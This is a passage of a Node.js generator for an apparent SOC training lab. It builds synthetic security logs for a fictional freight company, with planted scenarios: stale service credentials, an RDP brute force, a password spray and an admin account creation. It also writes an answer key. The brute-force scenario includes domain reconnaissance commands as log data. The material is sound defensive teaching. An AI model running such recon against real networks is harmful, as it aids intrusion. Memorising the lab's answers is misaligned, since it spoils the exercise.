#!/usr/bin/env node
/**
 * Night Shift SOC - deterministic dataset generator.
 *
 * Produces one week (2026-03-02 .. 2026-03-08, UTC) of telemetry for the fictional
 * company Halcyon Freight, with every Week 1 scenario planted in it, and writes:
 *
 *   lab/datasets/*.gz                  log files Splunk ingests (monitor input)
 *   lab/splunk-app/nightshift/lookups  asset + identity lookups
 *   grader/expected.json               per-index event counts (ingestion check)
 *   tools/.answer-key.json             plaintext answers (git-ignored)
 *
 * All "malicious" infrastructure uses reserved documentation ranges
 * (RFC 5737 IPs: 192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24, and
 * RFC 2606 domains: *.example) so the data never points at real systems.
 *
 * Same seed -> byte-identical output, so answer hashes stay stable.
 */
import fs from 'node:fs'
import path from 'node:path'
import zlib from 'node:zlib'
import crypto from 'node:crypto'
import { fileURLToPath } from 'node:url'

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
const OUT_DATA = path.join(ROOT, 'lab', 'datasets')
const OUT_LOOKUPS = path.join(ROOT, 'lab', 'splunk-app', 'nightshift', 'lookups')

// ---------------------------------------------------------------- PRNG
let seed = 0x5eed2026
function rand() {
  seed |= 0
  seed = (seed + 0x6d2b79f5) | 0
  let t = Math.imul(seed ^ (seed >>> 15), 1 | seed)
  t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t
  return ((t ^ (t >>> 14)) >>> 0) / 4294967296
}
const ri = (a, b) => a + Math.floor(rand() * (b - a + 1))
const pick = (arr) => arr[Math.floor(rand() * arr.length)]
const chance = (p) => rand() < p
const hex = (n) => Array.from({ length: n }, () => '0123456789abcdef'[ri(0, 15)]).join('')
const sha256Of = (s) => crypto.createHash('sha256').update(s).digest('hex').toUpperCase()
const guid = () => `{${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}}`.toUpperCase()

// ---------------------------------------------------------------- time
const DAY0 = Date.UTC(2026, 2, 2) // Mon 2 March 2026 00:00 UTC
const H = 3600e3
const M = 60e3
const S = 1e3
const dayStart = (d) => DAY0 + d * 24 * H
const at = (d, hh, mm = 0, ss = 0, ms = 0) => dayStart(d) + hh * H + mm * M + ss * S + ms
const iso = (t) => new Date(t).toISOString()
const isWeekend = (d) => d >= 5
/** a random business-hours timestamp on day d, weighted to 08:00-18:00 */
function workTime(d) {
  if (chance(0.9)) return at(d, ri(8, 17), ri(0, 59), ri(0, 59), ri(0, 999))
  return at(d, ri(0, 23), ri(0, 59), ri(0, 59), ri(0, 999))
}

// ---------------------------------------------------------------- environment
const DOMAIN = 'HALCYON'
const servers = [
  { host: 'DC01', ip: '10.10.1.10', role: 'Domain controller', dept: 'IT', owner: 'r.silva', crit: 'critical' },
  { host: 'DC02', ip: '10.10.1.11', role: 'Domain controller', dept: 'IT', owner: 'r.silva', crit: 'critical' },
  { host: 'JMP-01', ip: '10.10.1.20', role: 'RDP jump server (vendor access)', dept: 'IT', owner: 'j.okafor', crit: 'high' },
  { host: 'FS01', ip: '10.10.1.30', role: 'File server (department shares)', dept: 'IT', owner: 'r.silva', crit: 'critical' },
  { host: 'PRN-SRV01', ip: '10.10.2.30', role: 'Print server', dept: 'IT', owner: 'j.okafor', crit: 'medium' },
  { host: 'SW-REPO01', ip: '10.10.3.15', role: 'Internal software repository (sw.halcyon.local)', dept: 'IT', owner: 'j.okafor', crit: 'medium' },
  { host: 'BKP-01', ip: '10.10.4.10', role: 'Backup appliance - nightly offsite replication', dept: 'IT', owner: 'r.silva', crit: 'high' },
  { host: 'VULN-SCAN01', ip: '10.10.5.50', role: 'Vulnerability scanner - authorized weekly scan Sat 02:00 UTC', dept: 'Security', owner: 'd.whitlock', crit: 'medium' },
  { host: 'PROXY01', ip: '10.10.0.5', role: 'Web proxy', dept: 'IT', owner: 'r.silva', crit: 'high' },
]
const firstNames = ['amara', 'ben', 'carla', 'deepak', 'elena', 'farid', 'grace', 'hiro', 'ines', 'jonah', 'kofi', 'lena', 'mateo', 'nadia', 'oscar', 'priya', 'quinn', 'rosa', 'samir', 'tara', 'umar', 'vera', 'wen', 'xavier', 'yusuf', 'zoe', 'aiden', 'bea', 'cyrus', 'dalia', 'emil', 'fatima', 'gus', 'hana', 'ivan', 'jade']
const lastNames = ['ferreira', 'chen', 'osei', 'novak', 'patel', 'kowalski', 'mensah', 'larsen', 'ito', 'moreau', 'haddad', 'nkosi', 'walsh', 'rossi', 'kim', 'brennan', 'abara', 'lindqvist', 'santos', 'diaz', 'ahmed', 'fischer', 'okoro', 'park', 'reyes', 'singh', 'murphy', 'kaplan', 'vargas', 'bakker', 'tanaka', 'quist', 'hale', 'adeyemi', 'roux', 'jensen']

const depts = [
  { code: 'FIN', name: 'Finance', n: 8, net: '10.20.1.', base: 51 },
  { code: 'OPS', name: 'Operations', n: 15, net: '10.20.2.', base: 51 },
  { code: 'HR', name: 'Human Resources', n: 5, net: '10.20.3.', base: 31 },
  { code: 'IT', name: 'IT', n: 3, net: '10.20.4.', base: 21 },
]
const workstations = []
const users = []
// Named story characters pinned to specific workstations
const pinned = {
  'FIN-WS07': { user: 'm.chen', name: 'Mira Chen', title: 'Accounts Payable Specialist' },
  'FIN-WS03': { user: 'p.novak', name: 'Pavel Novak', title: 'Financial Analyst' },
  'OPS-WS12': { user: 't.larsen', name: 'Tove Larsen', title: 'Dispatch Coordinator' },
  'HR-WS01': { user: 'k.osei', name: 'Kwame Osei', title: 'HR Business Partner' },
  'HR-WS03': { user: 's.haddad', name: 'Sana Haddad', title: 'Payroll Officer' },
  'IT-WS01': { user: 'r.silva', name: 'Rui Silva', title: 'Systems Administrator', admin: true },
  'IT-WS02': { user: 'j.okafor', name: 'Joy Okafor', title: 'IT Support Lead', admin: true },
  'IT-WS03': { user: 'l.moreau', name: 'Luc Moreau', title: 'Network Engineer', admin: true },
}
const used = new Set(Object.values(pinned).map((p) => p.user))
let nameIdx = 0
for (const d of depts) {
  for (let i = 1; i <= d.n; i++) {
    const host = `${d.code}-WS${String(i).padStart(2, '0')}`
    const ip = d.net + (d.base + i - 1)
    let u = pinned[host]
    if (!u) {
      let user
      do {
        const f = firstNames[nameIdx % firstNames.length]
        const l = lastNames[(nameIdx * 7 + 3) % lastNames.length]
        nameIdx++
        user = `${f[0]}.${l}`
        u = { user, name: `${f[0].toUpperCase() + f.slice(1)} ${l[0].toUpperCase() + l.slice(1)}`, title: `${d.name} Staff` }
      } while (used.has(user))
      used.add(user)
    }
    workstations.push({ host, ip, dept: d.name, owner: u.user, role: 'Workstation', crit: 'low' })
    users.push({ user: u.user, name: u.name, dept: d.name, title: u.title, admin: !!u.admin, host, ip })
  }
}
// people with no workstation in scope (for spray targets / realism)
const extraUsers = ['d.whitlock', 'svc_print', 'svc_backup', 'svc_sql', 'administrator', 'a.ferreira']
users.push({ user: 'd.whitlock', name: 'Dana Whitlock', dept: 'Security', title: 'SOC Manager', admin: false })
users.push({ user: 'a.ferreira', name: 'Ana Ferreira', dept: 'IT', title: 'Vendor support contractor (uses JMP-01)', admin: false })
users.push({ user: 'svc_print', name: 'Print service account', dept: 'IT', title: 'Service account', admin: false })
users.push({ user: 'svc_backup', name: 'Backup service account', dept: 'IT', title: 'Service account', admin: false })
users.push({ user: 'svc_sql', name: 'SQL service account', dept: 'IT', title: 'Service account', admin: false })
const allHosts = [...servers, ...workstations]
const hostByName = Object.fromEntries(allHosts.map((h) => [h.host, h]))
const humanUsers = users.filter((u) => u.host)

// Benign external destinations (real, well-known services) for background noise
const benignSites = [
  { domain: 'www.microsoft.com', ip: '23.45.229.117' },
  { domain: 'login.microsoftonline.com', ip: '20.190.159.0' },
  { domain: 'outlook.office365.com', ip: '52.96.88.130' },
  { domain: 'teams.microsoft.com', ip: '52.113.194.132' },
  { domain: 'www.google.com', ip: '142.250.180.4' },
  { domain: 'fonts.googleapis.com', ip: '142.250.187.234' },
  { domain: 'www.linkedin.com', ip: '13.107.42.14' },
  { domain: 'slack.com', ip: '3.122.172.27' },
  { domain: 'github.com', ip: '140.82.121.4' },
  { domain: 'www.bbc.co.uk', ip: '151.101.0.81' },
  { domain: 'www.maersk.com', ip: '104.18.32.47' },
  { domain: 'www.dhl.com', ip: '23.212.250.64' },
  { domain: 'zoom.us', ip: '170.114.52.2' },
  { domain: 'update.googleapis.com', ip: '142.250.179.227' },
  { domain: 'ctldl.windowsupdate.com', ip: '93.184.215.201' },
  { domain: 'www.wikipedia.org', ip: '185.15.59.224' },
  { domain: 'www.salesforce.com', ip: '104.109.10.129' },
  { domain: 'cdn.jsdelivr.net', ip: '151.101.1.229' },
]
const benignUAs = [
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36 Edg/133.0.0.0',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:135.0) Gecko/20100101 Firefox/135.0',
  'Microsoft-Delivery-Optimization/10.0',
  'Microsoft Office/16.0 (Windows NT 10.0; Microsoft Outlook 16.0.18526; Pro)',
]

// ---------------------------------------------------------------- sinks
const win = []
const sysmon = []
const fw = []
const dns = []
const proxy = []
const answers = {}
const ans = (k, v) => {
  answers[k] = String(v)
}

let recordId = 1_200_000
function winEvent(t, Computer, EventCode, fields = {}, Channel = 'Security') {
  win.push({
    _t: t,
    TimeCreated: iso(t),
    Computer,
    Channel,
    EventCode,
    EventRecordID: recordId++,
    Provider: Channel === 'Security' ? 'Microsoft-Windows-Security-Auditing' : 'Service Control Manager',
    ...fields,
  })
}
const procIds = new Map()
function newPid() {
  return ri(1000, 19999)
}
function sysEvent(t, Computer, EventID, fields = {}) {
  sysmon.push({ _t: t, UtcTime: iso(t).replace('T', ' ').replace('Z', ''), Computer: `${Computer}.halcyon.local`, EventID, ...fields })
}
function fwLog(t, f) {
  const parts = [
    `${iso(t)} fw01`,
    `action=${f.action}`,
    `proto=${f.proto || 'tcp'}`,
    `src=${f.src}`,
    `spt=${f.spt ?? ri(49152, 65535)}`,
    `dst=${f.dst}`,
    `dpt=${f.dpt}`,
    `bytes_out=${f.out ?? 0}`,
    `bytes_in=${f.in ?? 0}`,
    `rule=${f.rule}`,
  ]
  fw.push({ _t: t, line: parts.join(' ') })
}
function dnsLog(t, src, query, qtype, rcode, answer) {
  dns.push({ _t: t, ts: iso(t), server: 'DC01', src_ip: src, query, qtype, rcode, answer: answer ?? '' })
}
function proxyLog(t, f) {
  const epoch = (t / 1000).toFixed(3)
  const line = `${epoch} ${String(f.elapsed ?? ri(20, 900)).padStart(6)} ${f.src} ${f.result}/${f.status} ${f.bytes} ${f.method} ${f.url} ${f.user || '-'} HIER_DIRECT/${f.dstIp} ${f.ctype || 'text/html'} "${f.ua}"`
  proxy.push({ _t: t, line })
}

// ---------------------------------------------------------------- background noise
const legitProcs = [
  { img: 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', parent: 'C:\\Windows\\explorer.exe', cmd: '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"' },
  { img: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE', parent: 'C:\\Windows\\explorer.exe', cmd: '"C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE"' },
  { img: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE', parent: 'C:\\Windows\\explorer.exe', cmd: '"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE" /dde' },
  { img: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE', parent: 'C:\\Windows\\explorer.exe', cmd: '"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" /n' },
  { img: 'C:\\Users\\%u\\AppData\\Local\\Microsoft\\Teams\\current\\Teams.exe', parent: 'C:\\Windows\\explorer.exe', cmd: '"C:\\Users\\%u\\AppData\\Local\\Microsoft\\Teams\\current\\Teams.exe" --system-initiated' },
  { img: 'C:\\Windows\\System32\\notepad.exe', parent: 'C:\\Windows\\explorer.exe', cmd: '"C:\\Windows\\System32\\notepad.exe"' },
  { img: 'C:\\Windows\\System32\\svchost.exe', parent: 'C:\\Windows\\System32\\services.exe', cmd: 'C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s Schedule', user: 'NT AUTHORITY\\SYSTEM' },
  { img: 'C:\\Windows\\System32\\taskhostw.exe', parent: 'C:\\Windows\\System32\\svchost.exe', cmd: 'taskhostw.exe' },
  { img: 'C:\\Program Files\\Windows Defender\\MsMpEng.exe', parent: 'C:\\Windows\\System32\\services.exe', cmd: '"C:\\Program Files\\Windows Defender\\MsMpEng.exe"', user: 'NT AUTHORITY\\SYSTEM' },
  { img: 'C:\\Windows\\System32\\SearchProtocolHost.exe', parent: 'C:\\Windows\\System32\\SearchIndexer.exe', cmd: '"C:\\Windows\\system32\\SearchProtocolHost.exe" Global\\UsGthrFltPipeMssGthrPipe1', user: 'NT AUTHORITY\\SYSTEM' },
  { img: 'C:\\Windows\\System32\\conhost.exe', parent: 'C:\\Windows\\System32\\svchost.exe', cmd: '\\??\\C:\\Windows\\system32\\conhost.exe 0xffffffff -ForceV1' },
  { img: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', parent: 'C:\\Windows\\System32\\svchost.exe', cmd: 'powershell.exe -ExecutionPolicy Bypass -File C:\\ProgramData\\Halcyon\\inventory.ps1', user: 'NT AUTHORITY\\SYSTEM' },
]
const procHashes = new Map()
const hashFor = (img) => {
  if (!procHashes.has(img)) procHashes.set(img, sha256Of('nss-bin:' + img))
  return procHashes.get(img)
}

function noiseDay(d) {
  const weekend = isWeekend(d)
  const activeUsers = humanUsers.filter(() => (weekend ? chance(0.08) : chance(0.95)))

  for (const u of activeUsers) {
    const ws = hostByName[u.host]
    // morning logon: TGT + logon on DC
    const t0 = weekend ? at(d, ri(9, 15), ri(0, 59), ri(0, 59)) : at(d, ri(7, 9), ri(0, 59), ri(0, 59), ri(0, 999))
    const dc = chance(0.6) ? 'DC01' : 'DC02'
    winEvent(t0, dc, 4768, { TargetUserName: u.user, TargetDomainName: DOMAIN, IpAddress: `::ffff:${ws.ip}`, Status: '0x0', TicketEncryptionType: '0x12', PreAuthType: '2' })
    winEvent(t0 + ri(200, 900), dc, 4624, {
      TargetUserName: u.user, TargetDomainName: DOMAIN, LogonType: 3, IpAddress: ws.ip, IpPort: ri(49152, 65535),
      WorkstationName: '-', LogonProcessName: 'Kerberos', AuthenticationPackageName: 'Kerberos', TargetLogonId: '0x' + hex(7),
    })
    // occasional typo on unlock (failure on DC)
    if (chance(0.12)) {
      const tf = t0 - ri(5, 40) * S
      winEvent(tf, dc, 4625, {
        TargetUserName: u.user, TargetDomainName: DOMAIN, LogonType: 3, IpAddress: ws.ip, IpPort: ri(49152, 65535),
        WorkstationName: u.host, Status: '0xC000006D', SubStatus: '0xC000006A', FailureReason: '%%2313',
        LogonProcessName: 'NtLmSsp', AuthenticationPackageName: 'NTLM',
      })
    }
    // file server access (several share logons)
    const nShare = weekend ? ri(0, 2) : ri(2, 6)
    for (let i = 0; i < nShare; i++) {
      const t = workTime(d)
      winEvent(t, 'FS01', 4624, {
        TargetUserName: u.user, TargetDomainName: DOMAIN, LogonType: 3, IpAddress: ws.ip, IpPort: ri(49152, 65535),
        WorkstationName: '-', LogonProcessName: 'Kerberos', AuthenticationPackageName: 'Kerberos', TargetLogonId: '0x' + hex(7),
      })
      winEvent(t + ri(60, 3600) * S, 'FS01', 4634, { TargetUserName: u.user, TargetDomainName: DOMAIN, LogonType: 3, TargetLogonId: '0x' + hex(7) })
    }
    // service tickets
    for (let i = 0; i < (weekend ? 1 : ri(3, 7)); i++) {
      winEvent(workTime(d), chance(0.5) ? 'DC01' : 'DC02', 4769, {
        TargetUserName: `${u.user}@HALCYON.LOCAL`, ServiceName: pick(['FS01$', 'PRN-SRV01$', 'krbtgt', 'SW-REPO01$', 'DC01$']),
        IpAddress: `::ffff:${ws.ip}`, Status: '0x0', TicketEncryptionType: '0x12',
      })
    }
    // admin special logon
    if (u.admin) {
      for (let i = 0; i < ri(1, 4); i++) {
        const t = workTime(d)
        const srv = pick(['DC01', 'FS01', 'PRN-SRV01', 'SW-REPO01'])
        winEvent(t, srv, 4624, {
          TargetUserName: u.user, TargetDomainName: DOMAIN, LogonType: pick([3, 10]), IpAddress: ws.ip, IpPort: ri(49152, 65535),
          WorkstationName: u.host, LogonProcessName: 'Kerberos', AuthenticationPackageName: 'Kerberos', TargetLogonId: '0x' + hex(7),
        })
        winEvent(t + 3, srv, 4672, { SubjectUserName: u.user, SubjectDomainName: DOMAIN, PrivilegeList: 'SeSecurityPrivilege SeBackupPrivilege SeRestorePrivilege SeTakeOwnershipPrivilege SeDebugPrivilege' })
      }
    }

    // sysmon process noise
    const nProc = weekend ? ri(2, 6) : ri(10, 22)
    for (let i = 0; i < nProc; i++) {
      const p = pick(legitProcs)
      const t = workTime(d)
      const img = p.img.replaceAll('%u', u.user)
      sysEvent(t, u.host, 1, {
        ProcessGuid: guid(), ProcessId: newPid(), Image: img, CommandLine: p.cmd.replaceAll('%u', u.user),
        CurrentDirectory: `C:\\Users\\${u.user}\\`, User: p.user || `${DOMAIN}\\${u.user}`, IntegrityLevel: p.user ? 'System' : 'Medium',
        Hashes: `SHA256=${hashFor(img)}`, ParentProcessGuid: guid(), ParentProcessId: newPid(), ParentImage: p.parent,
        ParentCommandLine: p.parent.endsWith('explorer.exe') ? 'C:\\Windows\\Explorer.EXE' : p.parent,
      })
    }
    // file creates
    for (let i = 0; i < (weekend ? 0 : ri(2, 6)); i++) {
      sysEvent(workTime(d), u.host, 11, {
        ProcessGuid: guid(), ProcessId: newPid(), Image: pick(['C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', 'C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE', 'C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE']),
        TargetFilename: pick([
          `C:\\Users\\${u.user}\\Downloads\\report_${ri(100, 999)}.pdf`,
          `C:\\Users\\${u.user}\\Documents\\shipment_tracker_${ri(1, 12)}.xlsx`,
          `C:\\Users\\${u.user}\\AppData\\Local\\Temp\\~DF${hex(4).toUpperCase()}.tmp`,
        ]),
        User: `${DOMAIN}\\${u.user}`,
      })
    }

    // web browsing: dns + firewall (proxy egress) + proxy log + sysmon netconn
    const nWeb = weekend ? ri(3, 10) : ri(25, 60)
    for (let i = 0; i < nWeb; i++) {
      const site = pick(benignSites)
      const t = workTime(d)
      if (chance(0.35)) dnsLog(t - ri(5, 200), ws.ip, site.domain, 'A', 'NOERROR', site.ip)
      const bytes = ri(800, 180000)
      proxyLog(t, {
        src: ws.ip, result: chance(0.15) ? 'TCP_HIT' : 'TCP_TUNNEL', status: 200, bytes, method: chance(0.85) ? 'CONNECT' : 'GET',
        url: chance(0.85) ? `${site.domain}:443` : `http://${site.domain}/`, user: u.user, dstIp: site.ip,
        ctype: '-', ua: pick(benignUAs),
      })
      fwLog(t + ri(1, 40), { action: 'allow', src: '10.10.0.5', dst: site.ip, dpt: 443, out: ri(400, 9000), in: bytes, rule: 'OUT-PROXY' })
      if (chance(0.2)) {
        sysEvent(t, u.host, 3, {
          ProcessGuid: guid(), ProcessId: newPid(), Image: 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', User: `${DOMAIN}\\${u.user}`,
          Protocol: 'tcp', Initiated: 'true', SourceIp: ws.ip, SourcePort: ri(49152, 65535), DestinationIp: '10.10.0.5', DestinationHostname: 'proxy01.halcyon.local', DestinationPort: 8080,
        })
      }
    }
    // internal dns noise
    for (let i = 0; i < (weekend ? 1 : ri(5, 12)); i++) {
      const tgt = pick(['fs01.halcyon.local', 'dc01.halcyon.local', 'prn-srv01.halcyon.local', 'sw.halcyon.local', 'proxy01.halcyon.local', 'wpad.halcyon.local'])
      const rc = tgt.startsWith('wpad') ? 'NXDOMAIN' : 'NOERROR'
      const ipMap = { 'fs01.halcyon.local': '10.10.1.30', 'dc01.halcyon.local': '10.10.1.10', 'prn-srv01.halcyon.local': '10.10.2.30', 'sw.halcyon.local': '10.10.3.15', 'proxy01.halcyon.local': '10.10.0.5' }
      dnsLog(workTime(d), ws.ip, tgt, 'A', rc, ipMap[tgt])
    }
  }

  // Server background: DC replication, windows update via firewall, inbound internet noise
  for (let h = 0; h < 24; h++) {
    for (let k = 0; k < 6; k++) {
      const t = at(d, h, ri(0, 59), ri(0, 59), ri(0, 999))
      fwLog(t, { action: 'allow', src: '10.10.1.10', dst: '10.10.1.11', dpt: pick([135, 389, 445, 88]), out: ri(200, 20000), in: ri(200, 20000), rule: 'INT-DC-REPL' })
    }
    // internet background radiation hitting the edge (blocked)
    for (let k = 0; k < ri(4, 10); k++) {
      const t = at(d, h, ri(0, 59), ri(0, 59), ri(0, 999))
      const src = `${pick([45, 80, 91, 104, 141, 159, 162, 167, 179, 185, 193, 194, 212])}.${ri(1, 254)}.${ri(1, 254)}.${ri(1, 254)}`
      fwLog(t, { action: 'deny', src, dst: '10.10.1.20', dpt: pick([22, 23, 445, 1433, 3306, 5900, 8080, 8443]), out: 0, in: 0, rule: 'IN-DEFAULT-DENY' })
    }
  }
  // JMP-01 is internet exposed on 3389 (a finding the learner should notice)
  for (let k = 0; k < (weekend ? 2 : 8); k++) {
    const t = workTime(d)
    // a.ferreira (vendor) legit RDP from their own office IP (real-looking, benign)
    if (k === 0 && !weekend) {
      winEvent(t, 'JMP-01', 4624, {
        TargetUserName: 'a.ferreira', TargetDomainName: DOMAIN, LogonType: 10, IpAddress: '81.2.69.160', IpPort: ri(49152, 65535),
        WorkstationName: 'VENDOR-LT22', LogonProcessName: 'User32', AuthenticationPackageName: 'Negotiate', TargetLogonId: '0x' + hex(7),
      })
      fwLog(t - 2 * S, { action: 'allow', src: '81.2.69.160', dst: '10.10.1.20', dpt: 3389, out: ri(200000, 900000), in: ri(30000, 90000), rule: 'IN-RDP-JMP' })
    }
  }
  // BKP-01 nightly offsite replication (top talker by bytes_out)
  for (let k = 0; k < 12; k++) {
    const t = at(d, 1, k * 5, ri(0, 59))
    fwLog(t, { action: 'allow', src: '10.10.4.10', dst: '52.95.150.20', dpt: 443, out: ri(1_100_000_000, 1_400_000_000), in: ri(20000, 60000), rule: 'OUT-BACKUP' })
  }
  if (!weekend) {
    // inventory script via SCCM-ish scheduled task on IT hosts
    for (let k = 0; k < 4; k++) {
      dnsLog(workTime(d), '10.10.1.30', 'ctldl.windowsupdate.com', 'A', 'NOERROR', '93.184.215.201')
    }
  }
}

// ---------------------------------------------------------------- scenarios
// S1: svc_print stale credentials after a password reset (Benign True Positive). Runs all week.
function scenarioSvcPrint() {
  const reset = at(0, 8, 58, 12)
  winEvent(reset, 'DC01', 4724, { TargetUserName: 'svc_print', TargetDomainName: DOMAIN, SubjectUserName: 'j.okafor', SubjectDomainName: DOMAIN })
  winEvent(reset + 500, 'DC01', 4738, { TargetUserName: 'svc_print', TargetDomainName: DOMAIN, SubjectUserName: 'j.okafor', SubjectDomainName: DOMAIN, PasswordLastSet: iso(reset) })
  let n = 0
  let lockouts = 0
  let lockoutsDay0 = 0
  let consecutive = 0
  for (let t = at(0, 9, 5, 0); t < dayStart(7); t += 5 * M) {
    const tt = t + ri(0, 1500)
    winEvent(tt, 'DC01', 4625, {
      TargetUserName: 'svc_print', TargetDomainName: DOMAIN, LogonType: 3, IpAddress: '10.10.2.30', IpPort: ri(49152, 65535),
      WorkstationName: 'PRN-SRV01', Status: '0xC000006D', SubStatus: '0xC000006A', FailureReason: '%%2313',
      LogonProcessName: 'NtLmSsp', AuthenticationPackageName: 'NTLM',
    })
    n++
    consecutive++
    if (consecutive === 10) {
      winEvent(tt + 40, 'DC01', 4740, { TargetUserName: 'svc_print', TargetDomainName: 'PRN-SRV01', SubjectUserName: 'DC01$', SubjectDomainName: DOMAIN })
      lockouts++
      if (tt < dayStart(1)) lockoutsDay0++
      consecutive = 0
    }
  }
  ans('s1.source_host', 'PRN-SRV01')
  ans('s1.source_ip', '10.10.2.30')
  ans('s1.reset_by', 'j.okafor')
  ans('s1.reset_eventcode', '4724')
  ans('s1.substatus', '0xC000006A')
  ans('s1.lockouts_day0', lockoutsDay0)
  ans('s1.total_failures', n)
}

// S2: RDP brute force against internet-exposed JMP-01 (True Positive). Tue 3 Mar 01:12.
function scenarioRdpBrute() {
  const ip = '203.0.113.77'
  let t = at(1, 1, 12, 4)
  const plan = [
    ...Array(120).fill('administrator'),
    ...Array(58).fill('admin'),
    ...Array(169).fill('a.ferreira'),
  ]
  // interleave a little like real tools do
  plan.sort(() => rand() - 0.5)
  // ensure a.ferreira attempts are the last block so the success follows
  const fer = plan.filter((x) => x === 'a.ferreira')
  const rest = plan.filter((x) => x !== 'a.ferreira')
  const seq = [...rest, ...fer]
  for (const name of seq) {
    t += ri(1800, 4500)
    winEvent(t, 'JMP-01', 4625, {
      TargetUserName: name, TargetDomainName: name === 'a.ferreira' ? DOMAIN : 'JMP-01', LogonType: 3, IpAddress: ip, IpPort: ri(40000, 65000),
      WorkstationName: 'WIN-K3V0Q2N8HT1', Status: '0xC000006D', SubStatus: name === 'admin' ? '0xC0000064' : '0xC000006A',
      FailureReason: '%%2313', LogonProcessName: 'NtLmSsp', AuthenticationPackageName: 'NTLM',
    })
    fwLog(t - 300, { action: 'allow', src: ip, dst: '10.10.1.20', dpt: 3389, out: ri(2000, 6000), in: ri(3000, 9000), rule: 'IN-RDP-JMP' })
  }
  const succ = at(1, 1, 32, 17)
  winEvent(succ - 1100, 'JMP-01', 4624, {
    TargetUserName: 'a.ferreira', TargetDomainName: DOMAIN, LogonType: 3, IpAddress: ip, IpPort: 51233, WorkstationName: 'WIN-K3V0Q2N8HT1',
    LogonProcessName: 'NtLmSsp', AuthenticationPackageName: 'NTLM', TargetLogonId: '0x3A7F21',
  })
  winEvent(succ, 'JMP-01', 4624, {
    TargetUserName: 'a.ferreira', TargetDomainName: DOMAIN, LogonType: 10, IpAddress: ip, IpPort: 51240, WorkstationName: 'WIN-K3V0Q2N8HT1',
    LogonProcessName: 'User32', AuthenticationPackageName: 'Negotiate', TargetLogonId: '0x3A80C4',
  })
  fwLog(succ - 3000, { action: 'allow', src: ip, dst: '10.10.1.20', dpt: 3389, out: 4_800_000, in: 210_000, rule: 'IN-RDP-JMP' })
  // attacker pokes around
  const cmds = ['whoami /all', 'net user /domain', 'net group "Domain Admins" /domain', 'nltest /dclist:halcyon.local', 'ipconfig /all']
  let tc = succ + 95 * S
  for (const c of cmds) {
    tc += ri(20, 70) * S
    sysEvent(tc, 'JMP-01', 1, {
      ProcessGuid: guid(), ProcessId: newPid(), Image: c.startsWith('whoami') ? 'C:\\Windows\\System32\\whoami.exe' : c.startsWith('nltest') ? 'C:\\Windows\\System32\\nltest.exe' : c.startsWith('ipconfig') ? 'C:\\Windows\\System32\\ipconfig.exe' : 'C:\\Windows\\System32\\net.exe',
      CommandLine: c, CurrentDirectory: 'C:\\Users\\a.ferreira\\', User: `${DOMAIN}\\a.ferreira`, IntegrityLevel: 'Medium',
      Hashes: `SHA256=${hashFor(c.split(' ')[0])}`, ParentProcessGuid: guid(), ParentProcessId: 6120, ParentImage: 'C:\\Windows\\System32\\cmd.exe', ParentCommandLine: '"C:\\Windows\\system32\\cmd.exe"',
    })
  }
  winEvent(succ + 31 * M + 12 * S, 'JMP-01', 4647, { TargetUserName: 'a.ferreira', TargetDomainName: DOMAIN, TargetLogonId: '0x3A80C4' })
  ans('s2.attacker_ip', ip)
  ans('s2.failed_count', seq.length)
  ans('s2.compromised_user', 'a.ferreira')
  ans('s2.success_logon_type', '10')
  ans('s2.success_time', '01:32:17')
  ans('s2.first_recon_cmd', cmds[0])
  ans('s2.target_host', 'JMP-01')
}

// S3: Password spray against JMP-01 (True Positive, no success). Wed 4 Mar 14:00.
function scenarioSpray() {
  const ip = '198.51.100.23'
  const real = humanUsers.slice(0, 36).map((u) => u.user)
  const fake = ['backup', 'test', 'scanner', 'guest01', 'sqladmin', 'helpdesk']
  const targets = [...real, ...fake]
  let t = at(2, 14, 0, 11)
  for (const name of targets) {
    t += ri(8000, 16000)
    const exists = !fake.includes(name)
    winEvent(t, 'JMP-01', 4625, {
      TargetUserName: name, TargetDomainName: exists ? DOMAIN : '', LogonType: 3, IpAddress: ip, IpPort: ri(40000, 65000),
      WorkstationName: '-', Status: exists ? '0xC000006D' : '0xC000006D', SubStatus: exists ? '0xC000006A' : '0xC0000064',
      FailureReason: '%%2313', LogonProcessName: 'NtLmSsp', AuthenticationPackageName: 'NTLM',
    })
    fwLog(t - 200, { action: 'allow', src: ip, dst: '10.10.1.20', dpt: 3389, out: ri(2000, 4000), in: ri(3000, 6000), rule: 'IN-RDP-JMP' })
  }
  ans('s3.attacker_ip', ip)
  ans('s3.distinct_users', targets.length)
  ans('s3.nonexistent_users', fake.length)
  ans('s3.auth_package', 'NTLM')
  ans('s3.success', 'no')
}

// S4: helpdesk_tmp admin account created under change CHG-2291 (Benign True Positive). Wed 4 Mar 10:15.
function scenarioNewAdmin() {
  const t = at(2, 10, 15, 3)
  winEvent(t, 'DC01', 4720, { TargetUserName: 'helpdesk_tmp', TargetDomainName: DOMAIN, SubjectUserName: 'j.okafor', SubjectDomainName: DOMAIN, SamAccountName: 'helpdesk_tmp', UserAccountControl: '%%2080 %%2082 %%2084' })
  winEvent(t + 2 * S, 'DC01', 4722, { TargetUserName: 'helpdesk_tmp', TargetDomainName: DOMAIN, SubjectUserName: 'j.okafor', SubjectDomainName: DOMAIN })
